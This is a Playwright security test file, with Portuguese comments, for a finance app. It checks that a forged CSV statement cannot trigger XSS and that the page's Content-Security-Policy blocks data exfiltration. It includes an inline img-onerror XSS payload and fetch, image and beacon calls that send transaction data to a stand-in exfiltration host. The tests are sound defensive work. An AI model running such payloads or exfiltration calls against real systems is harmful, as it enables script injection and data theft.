// Descrição de lançamento pode vir de um arquivo CSV/OFX importado — conteúdo
// NÃO confiável. Estes testes provam, no navegador de verdade, que uma fatura
// forjada não executa script e não injeta markup.
//
// Por que importa: o lançamento é GRAVADO e sincroniza para a nuvem. Um XSS
// aqui não seria um alerta passageiro: voltaria a executar em todo aparelho da
// pessoa, com acesso ao Firestore e ao token dela.
import { test, expect } from '@playwright/test';
import fs from 'node:fs';
import path from 'node:path';
import { criarUsuario, entrarNoApp, irParaMes, lancar, fecharApp } from './helpers.js';

test.afterAll(fecharApp);

const MALICIOSA = {
  name: 'fatura-maliciosa.csv',
  mimeType: 'text/csv',
  buffer: Buffer.from(
    fs.readFileSync(path.join(import.meta.dirname, '../fixtures/bancos/fatura-maliciosa.csv'), 'utf8')),
};

/** Lê as flags que um payload teria setado se tivesse executado. */
const xssExecutou = (page) => page.evaluate(() =>
  !!(window.__xss || window.__xss2 || window.__xss3));

test.describe('fatura forjada não executa script', () => {
  test('importar não dispara nenhum payload', async ({ page }) => {
    const { email } = await criarUsuario({ acessos: ['app_basico'] });
    await entrarNoApp(page, email);

    const errosDeConsole = [];
    page.on('pageerror', e => errosDeConsole.push(e.message));

    await page.locator('#nav-importar').click();
    await page.locator('#imp-arquivo').setInputFiles(MALICIOSA);
    await expect(page.locator('#imp-passo-previa')).toBeVisible();

    // A prévia mostra as descrições — e já é innerHTML.
    expect(await xssExecutou(page)).toBe(false);

    await page.locator('#imp-confirmar').click();
    await expect(page.locator('#ov-imp')).toBeHidden();
    expect(await xssExecutou(page)).toBe(false);
    expect(errosDeConsole).toEqual([]);
  });

  test('a lista de lançamentos mostra o payload como TEXTO, não como markup', async ({ page }) => {
    const { email } = await criarUsuario({ acessos: ['app_basico'] });
    await entrarNoApp(page, email);
    await page.locator('#nav-importar').click();
    await page.locator('#imp-arquivo').setInputFiles(MALICIOSA);
    await expect(page.locator('#imp-passo-previa')).toBeVisible();
    await page.locator('#imp-confirmar').click();

    await irParaMes(page, { ano: 2026, mes: 2 });
    await expect(page.locator('.lanc-item')).toHaveCount(5);
    expect(await xssExecutou(page)).toBe(false);

    // Nenhuma das tags injetadas virou elemento de verdade.
    await expect(page.locator('#lanc-list img')).toHaveCount(0);
    await expect(page.locator('#lanc-list svg')).toHaveCount(0);
    await expect(page.locator('#lanc-list script')).toHaveCount(0);
    await expect(page.locator('#lanc-list b')).toHaveCount(0);

    // E o texto aparece literal, para a pessoa ver o que o banco mandou.
    // (A lista é renderizada do mais recente para o mais antigo.)
    await expect(page.locator('.lanc-desc', { hasText: 'onerror' })).toContainText('<img src=x');
  });

  test('recarregar a página não reexecuta o payload gravado', async ({ page }) => {
    const { email } = await criarUsuario({ acessos: ['app_basico'] });
    await entrarNoApp(page, email);
    await page.locator('#nav-importar').click();
    await page.locator('#imp-arquivo').setInputFiles(MALICIOSA);
    await expect(page.locator('#imp-passo-previa')).toBeVisible();
    await page.locator('#imp-confirmar').click();

    await page.reload();
    await irParaMes(page, { ano: 2026, mes: 2 });
    expect(await xssExecutou(page)).toBe(false);
    await expect(page.locator('#lanc-list img')).toHaveCount(0);
  });

  test('o payload sincronizado não executa no outro dispositivo', async ({ page, browser }) => {
    const { email } = await criarUsuario({ acessos: ['app_basico'] });
    await entrarNoApp(page, email);
    await page.locator('#nav-importar').click();
    await page.locator('#imp-arquivo').setInputFiles(MALICIOSA);
    await expect(page.locator('#imp-passo-previa')).toBeVisible();
    await page.locator('#imp-confirmar').click();
    await page.waitForTimeout(1200);

    const outro = await browser.newContext();
    const page2 = await outro.newPage();
    await entrarNoApp(page2, email);
    await irParaMes(page2, { ano: 2026, mes: 2 });
    await expect(page2.locator('.lanc-item')).toHaveCount(5);
    expect(await xssExecutou(page2)).toBe(false);
    await expect(page2.locator('#lanc-list img')).toHaveCount(0);
    await outro.close();
  });

  test('o relatório PDF também escapa o payload', async ({ page }) => {
    const { email } = await criarUsuario({ acessos: ['app_basico'] });
    await entrarNoApp(page, email);
    await page.locator('#nav-importar').click();
    await page.locator('#imp-arquivo').setInputFiles(MALICIOSA);
    await expect(page.locator('#imp-passo-previa')).toBeVisible();
    await page.locator('#imp-confirmar').click();
    await irParaMes(page, { ano: 2026, mes: 2 });

    await page.evaluate(() => {
      window.__htmlImpresso = null;
      window.print = () => { window.__htmlImpresso = document.getElementById('print-area').innerHTML; };
    });
    await page.locator('#open-exp').click();
    await page.locator('#exp-pdf').click();
    await page.waitForFunction(() => window.__htmlImpresso !== null);

    const html = await page.evaluate(() => window.__htmlImpresso);
    expect(html).not.toContain('<img src=x');
    expect(html).not.toContain('<script>window.__xss2');
    expect(html).toContain('&lt;img src=x');
    expect(await xssExecutou(page)).toBe(false);
  });

  test('o Raio-X da fatura forjada também não executa nada', async ({ page }) => {
    const { email } = await criarUsuario({ acessos: ['raio_x'] });
    await entrarNoApp(page, email);
    await page.goto('/raio-x/?emu=1');
    await page.locator('#arquivo').setInputFiles(MALICIOSA);
    await page.locator('#etapa-resultado').waitFor({ state: 'visible' });

    expect(await xssExecutou(page)).toBe(false);
    await expect(page.locator('#res-completo img')).toHaveCount(0);
    await expect(page.locator('#res-completo svg')).toHaveCount(0);
    await expect(page.locator('#res-completo b')).toHaveCount(0);
  });

  test('texto legítimo com & não é estragado pelo escape', async ({ page }) => {
    const { email } = await criarUsuario({ acessos: ['app_basico'] });
    await entrarNoApp(page, email);
    await page.locator('#nav-importar').click();
    await page.locator('#imp-arquivo').setInputFiles(MALICIOSA);
    await expect(page.locator('#imp-passo-previa')).toBeVisible();
    await page.locator('#imp-confirmar').click();
    await irParaMes(page, { ano: 2026, mes: 2 });

    // Deve aparecer "Casas Bahia & Cia", não "Casas Bahia &amp; Cia".
    await expect(page.locator('.lanc-item', { hasText: 'Casas Bahia' }).locator('.lanc-desc'))
      .toHaveText('Casas Bahia & Cia');
  });

  test('digitar HTML à mão na descrição também é escapado', async ({ page }) => {
    const { email } = await criarUsuario({ acessos: ['app_basico'] });
    await entrarNoApp(page, email);
    await lancar(page, { tipo: 'saida', valor: 10, descricao: '<img src=x onerror=window.__xss=1>' });

    expect(await xssExecutou(page)).toBe(false);
    await expect(page.locator('#lanc-list img')).toHaveCount(0);
    await expect(page.locator('.lanc-desc', { hasText: 'onerror' })).toContainText('<img src=x');
  });
});

test.describe('a Content-Security-Policy é a garantia da promessa', () => {
  test('os headers de segurança são servidos', async ({ page }) => {
    const resposta = await page.goto('/raio-x/?emu=1');
    const h = resposta.headers();
    expect(h['content-security-policy']).toBeTruthy();
    expect(h['content-security-policy']).toContain("connect-src");
    expect(h['x-content-type-options']).toBe('nosniff');
    expect(h['x-frame-options']).toBe('DENY');
    expect(h['referrer-policy']).toBe('strict-origin-when-cross-origin');
  });

  test('a CSP BLOQUEIA enviar o extrato para um host de fora', async ({ page }) => {
    // Este é o teste que transforma "seu arquivo não sai do aparelho" de
    // intenção em garantia: mesmo que um script rodasse na página, ele não
    // conseguiria exfiltrar nada, porque connect-src não permite o destino.
    await page.goto('/raio-x/?emu=1');

    const resultado = await page.evaluate(async () => {
      try {
        await fetch('https://exfiltracao-exemplo.test/coleta', {
          method: 'POST', body: 'NETFLIX;55.90;2026-03-02',
        });
        return 'PASSOU';
      } catch (e) {
        return 'BLOQUEADO';
      }
    });
    expect(resultado).toBe('BLOQUEADO');
  });

  test('a CSP bloqueia exfiltração por imagem e por beacon também', async ({ page }) => {
    await page.goto('/raio-x/?emu=1');

    // O sinal confiável é o evento securitypolicyviolation. `sendBeacon`
    // devolve `true` só por ter ENFILEIRADO a requisição — a CSP a bloqueia
    // depois, então o retorno dele não serve para aferir nada.
    const violacoes = await page.evaluate(() => new Promise((resolve) => {
      const vistas = [];
      document.addEventListener('securitypolicyviolation', (e) => {
        vistas.push(e.violatedDirective || e.effectiveDirective);
      });

      const img = new Image();
      img.src = 'https://exfiltracao-exemplo.test/pixel.gif?d=NETFLIX';
      try { navigator.sendBeacon('https://exfiltracao-exemplo.test/b', 'dados'); } catch (e) {}

      setTimeout(() => resolve(vistas), 1500);
    }));

    // Tanto a imagem (img-src) quanto o beacon (connect-src) têm de violar.
    expect(violacoes.some(v => /img-src/.test(v))).toBe(true);
    expect(violacoes.some(v => /connect-src/.test(v))).toBe(true);
  });

  test('mas a CSP NÃO quebra o que o app precisa (Firebase, Google, fontes)', async ({ page }) => {
    // Teste que já pagou por si: a primeira versão da CSP bloqueava
    // apis.google.com/js/api.js, que o Firebase Auth carrega para o login com
    // Google — o login principal do app teria quebrado em produção.
    const bloqueados = [];
    page.on('console', (m) => {
      if (/Content Security Policy/i.test(m.text())) bloqueados.push(m.text().slice(0, 200));
    });
    page.on('requestfailed', (r) => {
      if ((r.failure() || {}).errorText === 'csp') bloqueados.push('csp: ' + r.url());
    });

    const { email } = await criarUsuario({ acessos: ['app_basico'] });
    await entrarNoApp(page, email);
    await lancar(page, { tipo: 'entrada', valor: 100, descricao: 'Teste CSP' });
    await expect(page.locator('#tot-ent')).toHaveText('R$ 100,00');

    // Dá tempo ao SDK de auth de carregar o que precisa do Google.
    await page.waitForTimeout(2000);
    expect(bloqueados).toEqual([]);
  });

  test('a página do Raio-X carrega sem violar a própria CSP', async ({ page }) => {
    const bloqueados = [];
    page.on('console', (m) => {
      if (/Content Security Policy/i.test(m.text())) bloqueados.push(m.text().slice(0, 200));
    });
    page.on('requestfailed', (r) => {
      if ((r.failure() || {}).errorText === 'csp') bloqueados.push('csp: ' + r.url());
    });

    await page.goto('/raio-x/?emu=1');
    await page.locator('#arquivo').setInputFiles(MALICIOSA);
    await page.locator('#etapa-resultado').waitFor({ state: 'visible' });
    await page.waitForTimeout(1500);
    expect(bloqueados).toEqual([]);
  });
});
